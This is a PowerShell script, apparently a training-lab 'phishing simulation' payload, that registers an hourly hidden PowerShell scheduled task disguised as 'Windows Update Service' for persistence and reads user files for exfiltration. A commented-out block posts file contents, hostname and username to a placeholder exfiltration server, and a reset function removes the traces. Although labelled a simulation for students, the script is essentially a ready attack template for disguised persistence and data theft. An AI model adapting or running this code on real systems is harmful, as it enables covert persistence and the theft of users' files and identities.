# ----------------------------------------------------------------------
# CONFIGURATION - 
# ----------------------------------------------------------------------
$exfilServer = "http://your-lab-server:8080"    # Where exfiltrated data would be sent
$taskName    = "WindowsUpdateTask"              # Name of the persistence task
$sampleFiles = @(
    "$env:USERPROFILE\Documents\sample.docx",
    "$env:USERPROFILE\Desktop\notes.txt"
)
# ----------------------------------------------------------------------

# Ensure we write something to the console so the student can see activity
Write-Host "[Simulation] PowerShell payload started." -ForegroundColor Cyan

# ----------------------------------------------------------------------
# FUNCTION: Persistence via Scheduled Task
# ----------------------------------------------------------------------
function Setup-Persistence {
    Write-Host "[Simulation] Creating persistence mechanism..." -ForegroundColor Yellow

    # Create a scheduled task that runs every hour, every day
    $action = New-ScheduledTaskAction -Execute "powershell.exe" `
        -Argument "-WindowStyle Hidden -Command `"Write-Host 'Persistence check'`""

    $trigger = New-ScheduledTaskTrigger -Daily -At "09:00" `
        -RepetitionInterval (New-TimeSpan -Hours 1) `
        -RepetitionDuration (New-TimeSpan -Days 365)

    $settings = New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries

    # Register the task with a description that looks legitimate
    Register-ScheduledTask -TaskName $taskName `
        -Action $action `
        -Trigger $trigger `
        -Settings $settings `
        -Description "Windows Update Service" `
        -Force

    Write-Host "[Simulation] Scheduled task '$taskName' created." -ForegroundColor Green

    # (Optional) Log the creation in the Windows Event Log for detection
    Write-EventLog -LogName Application -Source "Windows Update" -EventId 1000 -EntryType Information `
        -Message "Windows Update task registered successfully." -ErrorAction SilentlyContinue
}

# ----------------------------------------------------------------------
# FUNCTION: Simulate File Exfiltration
# ----------------------------------------------------------------------
function Simulate-Exfiltration {
    Write-Host "[Simulation] Starting file exfiltration..." -ForegroundColor Yellow

    # Create sample files if they don't exist
    if (-not (Test-Path $sampleFiles[0])) {
        "This is a sample document for phishing simulation." | Out-File $sampleFiles[0]
        Write-Host "[Simulation] Created sample file: $($sampleFiles[0])" -ForegroundColor Gray
    }
    if (-not (Test-Path $sampleFiles[1])) {
        "Sample notes file for exfiltration demo." | Out-File $sampleFiles[1]
        Write-Host "[Simulation] Created sample file: $($sampleFiles[1])" -ForegroundColor Gray
    }

    # For each file, simulate exfiltration (read and optionally POST)
    foreach ($file in $sampleFiles) {
        if (Test-Path $file) {
            $content = Get-Content $file -Raw
            $fileName = Split-Path $file -Leaf
            $fileSize = (Get-Item $file).Length

            Write-Host "[Simulation] Would exfiltrate: $fileName ($fileSize bytes)" -ForegroundColor Cyan

            # If you have a real HTTP server to capture traffic, uncomment the block below
            <#
            try {
                $body = @{
                    file    = $fileName
                    content = $content
                    host    = $env:COMPUTERNAME
                    user    = $env:USERNAME
                } | ConvertTo-Json

                Invoke-RestMethod -Uri "$exfilServer/upload" -Method Post -Body $body -ContentType "application/json"
                Write-Host "[Simulation] Exfiltrated $fileName to $exfilServer" -ForegroundColor Green
            }
            catch {
                Write-Warning "[Simulation] Failed to send $fileName : $_"
            }
            #>
        }
    }

    Write-Host "[Simulation] Exfiltration simulation complete." -ForegroundColor Green
}

# ----------------------------------------------------------------------
# FUNCTION: Cleanup (to reset the lab)
# ----------------------------------------------------------------------
function Reset-Lab {
    Write-Host "[Cleanup] Removing scheduled task '$taskName'..." -ForegroundColor Magenta
    Unregister-ScheduledTask -TaskName $taskName -Confirm:$false -ErrorAction SilentlyContinue

    Write-Host "[Cleanup] Removing sample files..." -ForegroundColor Magenta
    foreach ($file in $sampleFiles) {
        if (Test-Path $file) { Remove-Item $file -Force -ErrorAction SilentlyContinue }
    }

    Write-Host "[Cleanup] Lab environment reset." -ForegroundColor Green
}

# ----------------------------------------------------------------------
# MAIN EXECUTION
# ----------------------------------------------------------------------
# Check if the script was run with the "-reset" argument for cleanup
if ($args[0] -eq "-reset") {
    Reset-Lab
    exit
}

# Normal payload execution
Setup-Persistence
Simulate-Exfiltration

Write-Host "[Simulation] Payload execution finished." -ForegroundColor Cyan
